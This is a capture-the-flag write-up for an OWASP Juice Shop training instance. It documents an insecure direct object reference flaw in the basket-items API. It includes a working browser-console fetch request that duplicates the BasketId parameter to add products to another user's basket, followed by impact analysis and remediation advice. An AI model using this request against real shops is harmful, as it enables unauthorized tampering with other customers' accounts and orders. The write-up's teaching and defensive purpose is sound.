## methodology

### Steps followed
1. Login to the application with any user account (e.g., admin)
2. Open browser DevTools (F12) and go to Console tab
3. Execute fetch request to add item to another user's basket:
   ```javascript
    fetch('https://ctf.juice.cyber.epitest.eu/api/BasketItems/', {
      method: 'POST',
      cache: 'no-cache',
      headers: {
        'Content-type': 'application/json',
        'Authorization': `Bearer ${localStorage.getItem('token')}`
      },
      body: '{"ProductId":14,"BasketId":"1","quantity":1,"BasketId":"2"}'
    })
    .then(r => r.json())
    .then(d => console.log(d))
   ```
4. Modify `BasketId` to target another user's basket (try IDs: 1, 2, 3)
5. Successfully add items to victim's basket while authenticated as different user

### Techniques used
- **Insecure Direct Object Reference (IDOR)**
- **Parameter Manipulation**
- **Broken Access Control**
- **HTTP Request Tampering**

### Tools used
- Web Browser
- Browser Console (F12)

## vulnerabilities

### Vulnerability type
- **Broken Access Control**

### Affected components
- `/api/BasketItems` endpoint (POST method)
- Basket item creation logic in `routes/basketItems.ts`
- User authorization validation
- BasketId parameter handling

### Severity level
- **$$\color{#FFB302}{\text{High}}$$**: Unauthorized modification of other users shopping baskets without proper access control validation

## risks

### Business impact
- **Unauthorized basket manipulation**: Attacker can add items to other users' baskets without consent
- **Malicious product injection**: Force expensive or unwanted items into victim's cart
- **Financial fraud**: Victims may unknowingly purchase manipulated basket contents
- **Customer trust erosion**: Users lose confidence in shopping cart integrity
- **Billing disputes**: Increased customer service burden from disputed charges
- **Legal liability**: Potential lawsuits from unauthorized purchases

## actions

### Risk mitigation strategies
- Implement proper authorization checks to verify basket ownership before modifications
- Validate BasketId against authenticated user's basket ID
- Remove BasketId from client side requests
- Add audit logging for all basket modification attempts
- Implement rate limiting on basket operations

### Remediation fixes
- Add strict authorization check
- Implement basket ownership validation before any basket item operations
- Use parameterized queries
- Return 403 Forbidden for unauthorized basket access attempts

### Best security practices
- Never trust client provided identifiers for access control decisions
- Conduct regular security code reviews focusing on authorization logic